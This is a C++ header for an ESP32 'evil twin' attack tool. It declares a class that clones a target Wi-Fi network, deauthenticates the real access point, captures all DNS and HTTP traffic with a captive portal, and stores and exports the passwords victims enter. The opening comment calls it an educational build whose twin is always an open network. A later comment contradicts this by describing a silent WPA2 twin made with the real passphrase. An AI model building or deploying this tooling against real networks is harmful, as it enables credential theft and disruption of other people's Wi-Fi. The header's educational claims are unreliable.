/*
   ESP32 Deauther (Education Build) - evil twin

   The attack in four steps, which is exactly how the code is laid out:

     1. clone     - stand up an open AP using the target's SSID, and
                    optionally its BSSID, on the target's channel.
     2. displace  - deauth the real AP so its clients go looking for it
                    again and land on us instead (optional, --deauth).
     3. capture   - every DNS query resolves to us and every HTTP request
                    gets the portal, so the victim's own device pops the
                    "sign in to network" sheet without being asked.
     4. harvest   - whatever is typed into the form is stored and shown.

   What is deliberately NOT here: the captured passphrase is never tested
   against the real network. The teaching goal is to show that a password
   typed into a page that merely looks official is already lost. Validating
   it would turn a classroom demo into a working credential cracker without
   adding anything a student needs to see.

   Note that this cannot clone a WPA2 network's encryption - the twin is an
   open AP. That mismatch is the single most reliable thing to teach
   students to look for, and it is why "the network stopped asking for a
   password" is an alarm, not a convenience.
 */

#pragma once

#include <Arduino.h>

#include "config.h"

struct Credential {
    char     ssid[33];
    char     password[65];
    char     clientIP[16];
    uint8_t  clientMac[6];
    uint32_t uptime;      // millis() when captured
};

class EvilTwin {
    public:
        void begin();
        void update();

        /* apIndex refers to the scanner's AP list. withDeauth also runs a
           deauth against the real AP to speed up client migration. */
        /* key = nullptr or "" -> open network (the classic phishing twin).
           key = the REAL network's passphrase -> a WPA2 twin that victims
           join silently, with no portal and no visible difference. */
        bool start(int apIndex, bool withDeauth = false, const char* key = nullptr);
        bool startManual(const char* ssid, uint8_t channel, bool withDeauth = false,
                         const char* key = nullptr);

        bool   isSecured() const { return target_key[0] != 0; }
        String securityStr() const { return target_key[0] ? "WPA2" : "OPEN"; }
        void stop();

        bool isRunning() const { return running; }

        String  targetSSID() const  { return String(target_ssid); }
        uint8_t targetChannel() const { return target_channel; }
        int     clientCount() const;

        int         credCount() const { return cred_count; }
        Credential* cred(int i);
        void        clearCreds();
        String      credsJSON() const;
        void        printCreds() const;

    private:
        void setupRoutes();
        void handlePortal();
        void redirectToPortal();
        void handleAuth();
        void addCredential(const char* password, const String& ip);
        bool lookupClientMac(const String& ip, uint8_t* macOut);
        void logToFlash(const Credential& c);

        bool     running        = false;
        bool     deauth_paired  = false;
        char     target_ssid[33] = { 0 };
        uint8_t  target_bssid[6] = { 0 };
        uint8_t  target_channel  = 1;
        char     target_key[65]  = { 0 };   // empty = open
        bool     bssid_cloned    = false;

        /* Victims who submitted once get the "wrong password" page on the
           first try only if RETRY_ONCE is on; here we accept immediately. */
        Credential creds[MAX_CREDS];
        int        cred_count = 0;

        uint32_t last_deauth = 0;
};

extern EvilTwin evilTwin;
